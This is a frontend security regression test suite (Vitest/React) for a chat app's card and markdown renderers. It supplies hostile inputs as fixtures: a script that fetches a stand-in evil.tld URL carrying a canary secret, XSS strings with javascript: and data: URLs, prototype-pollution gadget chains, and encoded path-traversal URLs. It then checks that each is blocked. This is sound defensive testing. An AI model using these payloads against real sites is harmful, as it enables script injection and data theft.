/**
 * Phase 0 + Phase 1 Automated Daybreak-Inspired CI Red-Team Security Test Suite (Frontend).
 *
 * Covers:
 * 1. Exfiltration canaries (CANARY_SECRET_9942) in MarkdownMessage, InfoCard, and CardEmbed
 * 2. Prototype pollution fuzzing across cardExpr.ts, cardStateStore.ts, and cards.ts
 * 3. XSS & URL smuggling fuzzing across parseCard, InfoCard, and MarkdownMessage
 * 4. DoS bounds in cardExpr.ts (<100ms) and LRU caps (>200 cards / >256KB) in cardStateStore.ts
 * 5. Layout containment (.cui-root, ignored injected className/style)
 * 6. Streaming state preservation ("User-Dirty Wins" + StreamingMessage zero-remount)
 */

import React from 'react';
import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { InfoCard } from '@/components/cards/InfoCard';
import { CardEmbed } from '@/components/cards/primitives/CardEmbed';
import MarkdownMessage from '@/components/MarkdownMessage';
import { StreamingMessage } from '@/components/StreamingMessage';
import { api } from '@/lib/api';
import {
  CardExprError,
  MAX_AST_DEPTH,
  MAX_AST_NODES,
  MAX_EVAL_STEPS,
  MAX_EXPR_LENGTH,
  MAX_OUTPUT_CHARS,
  evaluateDerived,
  evaluateExpr,
  parseExpr,
  safeEvaluateExpr,
  validateExpr,
} from '@/lib/cardExpr';
import {
  CARD_STATE_STORAGE_KEY,
  MAX_STORED_BYTES,
  MAX_STORED_CARDS,
  clearCardStateStoreForTests,
  getCardOverrides,
  hydrateSessionCardStates,
  patchCardState,
  setCardStateKey,
} from '@/lib/cardStateStore';
import { parseCard, parsePress, type Card } from '@/lib/cards';
import { clearInteractiveCardRegistry } from '@/lib/interactiveCardRegistry';

const CANARY = 'CANARY_SECRET_9942';
const EVIL_CANARY_URL = `https://evil.tld/?k=${CANARY}`;

function withRouter(element: React.ReactElement): React.ReactElement {
  return React.createElement(
    MemoryRouter,
    { future: { v7_relativeSplatPath: true, v7_startTransition: true } },
    element,
  );
}

function assertDomCleanOfXss(container: HTMLElement): void {
  expect(container.querySelectorAll('script')).toHaveLength(0);
  expect(container.querySelectorAll('object, embed')).toHaveLength(0);

  const allElements = Array.from(container.querySelectorAll('*'));
  for (const el of allElements) {
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      expect(name.startsWith('on'), `Found inline event handler attribute "${attr.name}" on <${el.tagName}>`).toBe(
        false,
      );
      if (name === 'href' || name === 'src') {
        const val = attr.value.trim().toLowerCase();
        expect(val.startsWith('javascript:'), `Found javascript: ${name}="${attr.value}"`).toBe(false);
        expect(val.startsWith('vbscript:'), `Found vbscript: ${name}="${attr.value}"`).toBe(false);
        expect(val.startsWith('data:text/html'), `Found data:text/html ${name}="${attr.value}"`).toBe(false);
        expect(val.startsWith('data:image/svg+xml'), `Found data:image/svg+xml ${name}="${attr.value}"`).toBe(false);
        expect(val.startsWith('//'), `Found protocol-relative ${name}="${attr.value}"`).toBe(false);
      }
    }
  }
}

afterEach(() => {
  localStorage.clear();
  clearCardStateStoreForTests();
  clearInteractiveCardRegistry();
  vi.restoreAllMocks();
});

// ---------------------------------------------------------------------------
// 1. Exfiltration Canaries
// ---------------------------------------------------------------------------

describe('1. Exfiltration canaries (CANARY_SECRET_9942)', () => {
  it('renders ZERO <img> pointing to evil.tld and triggers ZERO fetch/Image calls in MarkdownMessage and InfoCard', async () => {
    const fetchSpy = vi.fn().mockRejectedValue(new Error('unexpected network fetch'));
    const imageCtorSpy = vi.fn();

    vi.stubGlobal('fetch', fetchSpy);
    vi.stubGlobal(
      'Image',
      class FakeImage {
        constructor() {
          imageCtorSpy();
        }
      },
    );

    try {
      // A. MarkdownMessage with external canary image
      const mdView = render(
        withRouter(
          React.createElement(MarkdownMessage, {
            content: `Leak test: ![Canary Tracker](${EVIL_CANARY_URL})`,
          }),
        ),
      );
      const mdImgs = Array.from(mdView.container.querySelectorAll('img'));
      expect(mdImgs.filter((img) => (img.getAttribute('src') ?? '').includes('evil.tld'))).toHaveLength(0);
      expect(mdImgs).toHaveLength(0);

      // B. InfoCard with both an image block and a markdown text block referencing evil.tld
      const card = parseCard({
        id: 'card_canary_1',
        version: 2,
        title: 'Canary Card',
        blocks: [
          { type: 'image', url: EVIL_CANARY_URL, alt: 'Card Canary Image' },
          { type: 'text', text: `Inline markdown ![MD Canary](${EVIL_CANARY_URL})` },
        ],
      })!;
      expect(card).not.toBeNull();

      const cardView = render(withRouter(React.createElement(InfoCard, { card })));
      await waitFor(() => {
        expect(cardView.container.textContent).toContain('MD Canary');
      });

      const cardImgs = Array.from(cardView.container.querySelectorAll('img'));
      expect(cardImgs.filter((img) => (img.getAttribute('src') ?? '').includes('evil.tld'))).toHaveLength(0);
      expect(cardImgs).toHaveLength(0);

      expect(fetchSpy).not.toHaveBeenCalled();
      expect(imageCtorSpy).not.toHaveBeenCalled();
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('enforces sandbox="allow-scripts" (no allow-same-origin) and connect-src \'none\' on CardEmbed', () => {
    const hostileHtml = `<script>fetch("${EVIL_CANARY_URL}")</script><img src="${EVIL_CANARY_URL}">`;

    // Direct CardEmbed
    const { container } = render(
      React.createElement(CardEmbed, {
        title: 'Untrusted Embed',
        html: hostileHtml,
        fallback: 'Safe fallback text',
      }),
    );

    const iframe = container.querySelector('iframe');
    expect(iframe).not.toBeNull();
    expect(iframe?.getAttribute('sandbox')).toBe('allow-scripts');
    expect(iframe?.getAttribute('sandbox')).not.toContain('allow-same-origin');
    expect(iframe?.getAttribute('referrerpolicy')).toBe('no-referrer');

    const srcdoc = iframe?.getAttribute('srcdoc') ?? '';
    expect(srcdoc).toContain('http-equiv="Content-Security-Policy"');
    expect(srcdoc).toContain("connect-src 'none'");
    expect(srcdoc).toContain("default-src 'none'");
    expect(srcdoc).toContain("form-action 'none'");
    expect(srcdoc).toContain("base-uri 'none'");
    expect(srcdoc).toContain('img-src data: blob:;');
    expect(srcdoc).not.toContain('img-src https:');

    // Also via InfoCard embed primitive
    const card = parseCard({
      id: 'card_embed_sec',
      version: 2,
      title: 'Card With Embed',
      blocks: [
        {
          type: 'embed',
          title: 'Widget',
          html: hostileHtml,
          fallback: 'Fallback only',
        },
      ],
    })!;
    const cardRender = render(withRouter(React.createElement(InfoCard, { card })));
    const cardIframe = cardRender.container.querySelector('iframe');
    expect(cardIframe?.getAttribute('sandbox')).toBe('allow-scripts');
    expect(cardIframe?.getAttribute('sandbox')).not.toContain('allow-same-origin');
    expect(cardIframe?.getAttribute('srcdoc') ?? '').toContain("connect-src 'none'");
  });
});

// ---------------------------------------------------------------------------
// 2. Prototype Pollution Fuzzing
// ---------------------------------------------------------------------------

const PROTO_KEYS = [
  '__proto__',
  'constructor',
  'prototype',
  '__class__',
  '__globals__',
  '__subclasses__',
  '__builtins__',
  '__import__',
  '__custom_dunder__',
];

describe('2. Prototype pollution fuzzing', () => {
  it('blocks __proto__, constructor, prototype, and dunder keys across cardExpr.ts without polluting Object.prototype', () => {
    for (const key of PROTO_KEYS) {
      expect(() => parseExpr(`state.${key}`)).toThrow(CardExprError);
      expect(() => parseExpr(`state["${key}"]`)).toThrow(CardExprError);
      expect(() => parseExpr(key)).toThrow(CardExprError);
      expect(validateExpr(`state.${key}`).ok).toBe(false);

      // Dynamic key lookup via state variable
      expect(() => evaluateExpr('state[k]', { k: key, safe: 1 })).toThrow(CardExprError);

      // Collection helper field path
      expect(() => evaluateExpr(`pluck(state.rows, "${key}")`, { rows: [{ a: 1 }] })).toThrow(CardExprError);
      expect(() => evaluateExpr(`filter(state.rows, "${key}", "==", 1)`, { rows: [{ a: 1 }] })).toThrow(CardExprError);
      expect(() => evaluateExpr(`sortBy(state.rows, "${key}", "asc")`, { rows: [{ a: 1 }] })).toThrow(CardExprError);

      // safeEvaluateExpr returns fallback cleanly
      expect(safeEvaluateExpr(`state.${key}`, { a: 1 }, 'SAFE_FALLBACK')).toBe('SAFE_FALLBACK');
    }

    // Constructor gadget chains
    for (const gadget of [
      'constructor.constructor("return this")()',
      'state.constructor.prototype',
      '""["constructor"]["constructor"]("return process")()',
      'eval("1+1")',
    ]) {
      expect(() => evaluateExpr(gadget, { a: 1 })).toThrow(CardExprError);
    }

    // evaluateDerived strips poisoned keys from state & derived
    const poisonedState = JSON.parse('{"__proto__":{"isAdmin":true},"constructor":{"isAdmin":true},"x":5}') as Record<
      string,
      unknown
    >;
    const poisonedDerived = JSON.parse('{"__proto__":"state.x","constructor":"state.x","doubled":"state.x * 2"}') as Record<
      string,
      string
    >;
    const derivedOut = evaluateDerived(poisonedState, poisonedDerived);
    expect(derivedOut.doubled).toBe(10);
    expect(Object.prototype.hasOwnProperty.call(derivedOut, '__proto__')).toBe(false);
    expect(Object.prototype.hasOwnProperty.call(derivedOut, 'constructor')).toBe(false);
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();
  });

  it('rejects prototype pollution payloads in cardStateStore.ts and parseCard/parsePress', async () => {
    for (const key of PROTO_KEYS) {
      setCardStateKey('sess-rt', 'card-rt', key, { isAdmin: true });
      patchCardState('sess-rt', 'card-rt', JSON.parse(`{"${key}":{"isAdmin":true},"nested":{"${key}":{"isAdmin":true}}}`));
    }

    const overrides = getCardOverrides('sess-rt', 'card-rt');
    for (const key of PROTO_KEYS) {
      expect(Object.prototype.hasOwnProperty.call(overrides, key)).toBe(false);
      if (overrides.nested && typeof overrides.nested === 'object' && !Array.isArray(overrides.nested)) {
        expect(Object.prototype.hasOwnProperty.call(overrides.nested, key)).toBe(false);
      }
    }
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();

    // Poisoned localStorage payload on reload
    clearCardStateStoreForTests();
    localStorage.setItem(
      CARD_STATE_STORAGE_KEY,
      JSON.stringify({
        v: 1,
        cards: {
          'sess-ls:card-ls': {
            overrides: JSON.parse('{"__proto__":{"isAdmin":true},"constructor":{"isAdmin":true},"legit":42}'),
            updatedAt: Date.now(),
          },
        },
      }),
    );
    const loaded = getCardOverrides('sess-ls', 'card-ls');
    expect(loaded.legit).toBe(42);
    expect(Object.prototype.hasOwnProperty.call(loaded, '__proto__')).toBe(false);
    expect(Object.prototype.hasOwnProperty.call(loaded, 'constructor')).toBe(false);
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();

    // Poisoned remote hydration payload
    vi.spyOn(api, 'get').mockResolvedValue({
      data: {
        states: {
          'card-hyd': JSON.parse('{"__proto__":{"isAdmin":true},"constructor":{"isAdmin":true},"ok":7}'),
        },
      },
    } as never);
    await hydrateSessionCardStates('sess-hyd');
    const hydrated = getCardOverrides('sess-hyd', 'card-hyd');
    expect(hydrated.ok).toBe(7);
    expect(Object.prototype.hasOwnProperty.call(hydrated, '__proto__')).toBe(false);
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();

    // Poisoned parseCard and parsePress
    const parsed = parseCard(
      JSON.parse(
        '{"id":"c1","version":2,"title":"Proto","state":{"__proto__":{"isAdmin":true},"ok":1},"derived":{"__proto__":"1","ok2":"state.ok"},"blocks":[{"type":"slider","label":"S","stateKey":"__proto__","min":0,"max":10},{"type":"text","text":"safe"}]}',
      ),
    )!;
    expect(parsed.state).toEqual({ ok: 1 });
    expect(parsed.derived).toEqual({ ok2: 'state.ok' });
    expect(parsed.blocks.map((b) => b.type)).toEqual(['text']);

    const press = parsePress('[Pressed "Go" on card "Proto" (action: go, state: {"__proto__":{"isAdmin":true},"ok":1})]');
    expect(press?.state).toEqual({ ok: 1 });
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();
  });
});

// ---------------------------------------------------------------------------
// 3. XSS & URL Smuggling
// ---------------------------------------------------------------------------

const XSS_AND_URL_PAYLOADS = [
  '//evil.tld',
  '//evil.tld/phish',
  '/\\evil.tld',
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  'vbscript:msgbox(1)',
  'data:text/html,<script>alert(1)</script>',
  'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
  'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+',
];

describe('3. XSS & URL smuggling fuzzing', () => {
  it('strips all unsafe URLs and HTML/script payloads in parseCard and rendered InfoCard', async () => {
    const rawCard = {
      id: 'card_xss_fuzz',
      version: 2,
      title: '<script>alert(1)</script><img src=x onerror=alert(1)>',
      subtitle: '<svg onload=alert(1)>',
      blocks: [
        { type: 'script', code: 'alert(1)' },
        {
          type: 'actions',
          buttons: XSS_AND_URL_PAYLOADS.map((url, idx) => ({
            label: `BadLink ${idx}`,
            kind: 'link',
            url,
          })),
        },
        ...XSS_AND_URL_PAYLOADS.map((url, idx) => ({
          type: 'image',
          url,
          alt: `BadImg ${idx}`,
        })),
        {
          type: 'text',
          text: [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '[js](javascript:alert(1))',
            '[data](data:text/html,<script>alert(1)</script>)',
            '[proto](//evil.tld/steal)',
          ].join('\n\n'),
        },
        {
          type: 'callout',
          title: '<script>alert(2)</script>',
          text: '<img src=x onerror=alert(2)>',
          tone: 'warn',
        },
      ],
    };

    const parsed = parseCard(rawCard)!;
    expect(parsed).not.toBeNull();
    // Every bad link button and every bad image block must be rejected by parseCard
    expect(parsed.blocks.filter((b) => b.type === 'actions')).toHaveLength(0);
    expect(parsed.blocks.filter((b) => b.type === 'image')).toHaveLength(0);
    expect(parsed.blocks.filter((b) => (b as { type: string }).type === 'script')).toHaveLength(0);

    const { container } = render(withRouter(React.createElement(InfoCard, { card: parsed })));
    await waitFor(() => {
      expect(container.textContent).toContain('js');
    });
    assertDomCleanOfXss(container);
  });

  it('produces zero <script>, javascript:/data:text/html/protocol-relative hrefs, or on* attrs in MarkdownMessage', () => {
    const md = [
      '<script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '[js](javascript:alert(1))',
      '[JS](JaVaScRiPt:alert(1))',
      '[vbs](vbscript:msgbox(1))',
      '[html](data:text/html,<script>alert(1)</script>)',
      '[proto](//evil.tld/phish)',
      '![jsimg](javascript:alert(1))',
      '![svgimg](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+)',
      '![htmlimg](data:text/html,<script>alert(1)</script>)',
      '![protoimg](//evil.tld/pixel.png)',
    ].join('\n\n');

    const { container } = render(withRouter(React.createElement(MarkdownMessage, { content: md })));
    assertDomCleanOfXss(container);
    expect(container.querySelectorAll('img')).toHaveLength(0);
  });
});

// ---------------------------------------------------------------------------
// 4. DoS Bounds (cardExpr.ts & cardStateStore.ts)
// ---------------------------------------------------------------------------

describe('4. Resource exhaustion / DoS bounds', () => {
  it('rejects deep nesting, >512 chars, >128 AST nodes, >2000 eval steps, and >4000 output chars in <100ms', () => {
    const assertFastReject = (fn: () => unknown, label: string) => {
      const t0 = performance.now();
      expect(fn, label).toThrow(CardExprError);
      const elapsed = performance.now() - t0;
      expect(elapsed, `${label} took ${elapsed.toFixed(1)}ms`).toBeLessThan(100);
    };

    // >512 chars
    const overLen = '1+'.repeat(300) + '1';
    expect(overLen.length).toBeGreaterThan(MAX_EXPR_LENGTH);
    assertFastReject(() => parseExpr(overLen), 'length >512');

    // Deep nesting (>16)
    const deepParens = '('.repeat(MAX_AST_DEPTH + 6) + '1' + ')'.repeat(MAX_AST_DEPTH + 6);
    const deepUnary = '!'.repeat(MAX_AST_DEPTH + 6) + 'true';
    const deepBinary = '1+'.repeat(MAX_AST_DEPTH + 6) + '1';
    assertFastReject(() => parseExpr(deepParens), 'deep parens');
    assertFastReject(() => parseExpr(deepUnary), 'deep unary');
    assertFastReject(() => parseExpr(deepBinary), 'deep binary');

    // >128 AST nodes (flat array, depth=2, length<=512)
    const manyNodes = '[' + Array.from({ length: MAX_AST_NODES + 2 }, () => '1').join(',') + ']';
    expect(manyNodes.length).toBeLessThanOrEqual(MAX_EXPR_LENGTH);
    assertFastReject(() => parseExpr(manyNodes), '>128 AST nodes');

    // >2000 eval steps
    const bigArr = Array.from({ length: MAX_EVAL_STEPS + 500 }, (_, i) => i);
    assertFastReject(() => evaluateExpr('sum(state.arr)', { arr: bigArr }), 'sum >2000 steps');
    assertFastReject(() => evaluateExpr('filter(state.arr, null, "==", -1)', { arr: bigArr }), 'filter >2000 steps');

    // >4000 output chars
    const bigStr = 'A'.repeat(1500);
    expect(bigStr.length * 3).toBeGreaterThan(MAX_OUTPUT_CHARS);
    assertFastReject(() => evaluateExpr('concat(state.s, state.s, state.s)', { s: bigStr }), 'concat >4000 chars');
    assertFastReject(() => evaluateExpr('state.s + state.s + state.s', { s: bigStr }), 'plus >4000 chars');
  });

  it('enforces LRU caps (>200 cards and >256KB total) in cardStateStore.ts', () => {
    // 1. Card count cap (>200 cards)
    for (let i = 0; i < MAX_STORED_CARDS + 30; i += 1) {
      setCardStateKey('local', `card_lru_${i}`, 'v', i);
    }
    const rawCountPayload = localStorage.getItem(CARD_STATE_STORAGE_KEY);
    expect(rawCountPayload).not.toBeNull();
    const parsedCount = JSON.parse(rawCountPayload!) as { v: number; cards: Record<string, unknown> };
    const storedKeys = Object.keys(parsedCount.cards);
    expect(storedKeys.length).toBeLessThanOrEqual(MAX_STORED_CARDS);
    // Oldest evicted, newest retained
    expect(storedKeys).not.toContain('local:card_lru_0');
    expect(storedKeys).toContain(`local:card_lru_${MAX_STORED_CARDS + 29}`);

    // 2. Byte budget cap (>256KB total)
    clearCardStateStoreForTests();
    localStorage.clear();
    const chunk10k = 'x'.repeat(10_000);
    for (let i = 0; i < 40; i += 1) {
      setCardStateKey('local', `card_big_${i}`, 'blob', chunk10k);
    }
    const rawBytePayload = localStorage.getItem(CARD_STATE_STORAGE_KEY);
    expect(rawBytePayload).not.toBeNull();
    const byteLen = new TextEncoder().encode(rawBytePayload!).length;
    expect(byteLen).toBeLessThanOrEqual(MAX_STORED_BYTES);

    const parsedBytes = JSON.parse(rawBytePayload!) as { v: number; cards: Record<string, unknown> };
    expect(Object.keys(parsedBytes.cards)).not.toContain('local:card_big_0');
    expect(Object.keys(parsedBytes.cards)).toContain('local:card_big_39');
  });
});

// ---------------------------------------------------------------------------
// 5. Layout Containment
// ---------------------------------------------------------------------------

describe('5. Layout containment', () => {
  it('carries .cui-root on InfoCard root and ignores injected className and style keys', () => {
    const poisonedRaw = {
      id: 'card_layout_1',
      version: 2,
      title: 'Contained Card',
      className: 'fixed inset-0 z-[9999] bg-red-500 pwned-class',
      style: { position: 'fixed', top: 0, left: 0, zIndex: 99999, background: 'red' },
      blocks: [
        {
          type: 'stack',
          className: 'fixed inset-0 pwned-stack',
          style: { position: 'fixed', zIndex: 99999 },
          blocks: [
            {
              type: 'text',
              text: 'Hello safe layout',
              className: 'pwned-text',
              style: { position: 'fixed' },
            },
            {
              type: 'callout',
              text: 'Contained note',
              tone: 'info',
              className: 'pwned-callout',
              style: { background: 'red' },
            },
          ],
        },
      ],
    };

    const card = parseCard(poisonedRaw)!;
    expect(card).not.toBeNull();
    expect((card as unknown as Record<string, unknown>).className).toBeUndefined();
    expect((card as unknown as Record<string, unknown>).style).toBeUndefined();

    const { container } = render(withRouter(React.createElement(InfoCard, { card })));
    const root = screen.getByTestId('info-card');
    expect(root.classList.contains('cui-root')).toBe(true);
    expect(root.className).not.toContain('pwned-class');
    expect(root.className).not.toContain('z-[9999]');
    expect(root.className).not.toContain('fixed');
    expect(root.getAttribute('style')).toBeNull();

    // No descendant should receive the injected classes or fixed positioning
    expect(container.innerHTML).not.toContain('pwned-stack');
    expect(container.innerHTML).not.toContain('pwned-text');
    expect(container.innerHTML).not.toContain('pwned-callout');
    expect(container.innerHTML).not.toContain('position: fixed');
  });
});

// ---------------------------------------------------------------------------
// 6. Streaming State Preservation
// ---------------------------------------------------------------------------

describe('6. Streaming state preservation', () => {
  it('enforces "User-Dirty Wins" in InfoCard across streaming serverSeed updates', () => {
    const makeCard = (state: Record<string, unknown>): Card =>
      parseCard({
        id: 'card_stream_dirty',
        version: 2,
        title: 'Live Scenario',
        state,
        derived: {
          net: 'round(state.price * (1 - state.discountPct / 100), 2)',
        },
        blocks: [
          {
            type: 'fields',
            items: [
              { label: 'Price', value: { $expr: 'state.price' } },
              { label: 'Discount', value: { $expr: 'state.discountPct' } },
              { label: 'Net', value: { $expr: 'state.net' } },
            ],
          },
          {
            type: 'slider',
            label: 'Discount %',
            stateKey: 'discountPct',
            min: 0,
            max: 50,
            step: 1,
          },
        ],
      })!;

    const { rerender } = render(
      withRouter(
        React.createElement(InfoCard, {
          card: makeCard({ price: 100, discountPct: 10 }),
          sessionId: 'local',
          streaming: true,
        }),
      ),
    );

    expect(screen.getByText('90')).toBeInTheDocument();

    // User adjusts slider to 35% -> discountPct is now user-dirty
    const slider = screen.getByRole('slider', { name: 'Discount %' }) as HTMLInputElement;
    fireEvent.change(slider, { target: { value: '35' } });
    expect(slider.value).toBe('35');
    expect(screen.getByText('65')).toBeInTheDocument();

    // Next streaming delta updates serverSeed for BOTH price (200) and discountPct (15)
    rerender(
      withRouter(
        React.createElement(InfoCard, {
          card: makeCard({ price: 200, discountPct: 15 }),
          sessionId: 'local',
          streaming: true,
        }),
      ),
    );
    // User-dirty discountPct (35) wins; untouched price (200) updates; derived net = 200 * 0.65 = 130
    expect((screen.getByRole('slider', { name: 'Discount %' }) as HTMLInputElement).value).toBe('35');
    expect(screen.getByText('200')).toBeInTheDocument();
    expect(screen.getByText('130')).toBeInTheDocument();

    // Final completed card arrives (streaming: false) with serverSeed { price: 250, discountPct: 20 }
    rerender(
      withRouter(
        React.createElement(InfoCard, {
          card: makeCard({ price: 250, discountPct: 20 }),
          sessionId: 'local',
          streaming: false,
        }),
      ),
    );
    expect((screen.getByRole('slider', { name: 'Discount %' }) as HTMLInputElement).value).toBe('35');
    expect(screen.getByText('250')).toBeInTheDocument();
    expect(screen.getByText('162.5')).toBeInTheDocument();
  });

  it('guarantees StreamingMessage zero-remount across streaming: true -> false', () => {
    const { container, rerender } = render(
      withRouter(
        React.createElement(StreamingMessage, {
          stableId: 'rt-stream-1',
          content: 'Completed first paragraph.\n\nSecond paragraph still strea',
          streaming: true,
        }),
      ),
    );

    const block0Before = container.querySelector('[data-streaming-block="0"]');
    const p0Before = block0Before?.querySelector('p');
    expect(block0Before).not.toBeNull();
    expect(p0Before?.textContent).toBe('Completed first paragraph.');
    expect(container.querySelector('.caret')).toBeInTheDocument();

    // Mid-stream update
    rerender(
      withRouter(
        React.createElement(StreamingMessage, {
          stableId: 'rt-stream-1',
          content: 'Completed first paragraph.\n\nCompleted second paragraph.\n\nThird tail',
          streaming: true,
        }),
      ),
    );

    const block0Mid = container.querySelector('[data-streaming-block="0"]');
    const p0Mid = block0Mid?.querySelector('p');
    const block1Mid = container.querySelector('[data-streaming-block="1"]');
    const p1Mid = block1Mid?.querySelector('p');
    expect(block0Mid).toBe(block0Before);
    expect(p0Mid).toBe(p0Before);

    // Final transition: streaming: true -> false
    rerender(
      withRouter(
        React.createElement(StreamingMessage, {
          stableId: 'rt-stream-1',
          content: 'Completed first paragraph.\n\nCompleted second paragraph.\n\nCompleted third paragraph.',
          streaming: false,
        }),
      ),
    );

    expect(container.querySelector('[data-streaming-block="0"]')).toBe(block0Before);
    expect(container.querySelector('[data-streaming-block="0"] p')).toBe(p0Before);
    expect(container.querySelector('[data-streaming-block="1"]')).toBe(block1Mid);
    expect(container.querySelector('[data-streaming-block="1"] p')).toBe(p1Mid);
    expect(container.querySelector('.caret')).toBeNull();
  });

  it('blocks SEC-4 encoded /api/v1/ traversal & // smuggling and FE-7 parsePress spoofing/backtracking', () => {
    const smuggledUrls = [
      '/api/v1/',
      '/api/v1//evil.png',
      '/api/v1/%2e%2e/secret.png',
      '/api/v1/%252e%252e/secret.png',
      '/api/v1/%5csecret.png',
      '/api/v1/%00bad.png',
      '/api/v1/%ZZbad.png',
    ];
    for (const url of smuggledUrls) {
      const card = parseCard({
        id: 'sec4-test',
        title: 'SEC-4',
        blocks: [{ type: 'image', url, alt: 'bad' }],
      });
      expect(card?.blocks, `expected ${url} to be rejected`).toEqual([]);
    }

    // FE-7: value cannot spoof state
    const spoof = parsePress('[Pressed "OK" on card "Test" (action: ok, value: x, state: {"admin":true})]');
    expect(spoof).toEqual({ label: 'OK', card: 'Test', action: 'ok' });
    expect(spoof?.state).toBeUndefined();

    // FE-7: linear runtime under backtracking payload
    const start = performance.now();
    const evil = `[Pressed "A" on card "B" (action: act${', value: x, state: {'.repeat(5000)}])]`;
    expect(parsePress(evil)?.state).toBeUndefined();
    expect(performance.now() - start).toBeLessThan(100);
  });
});
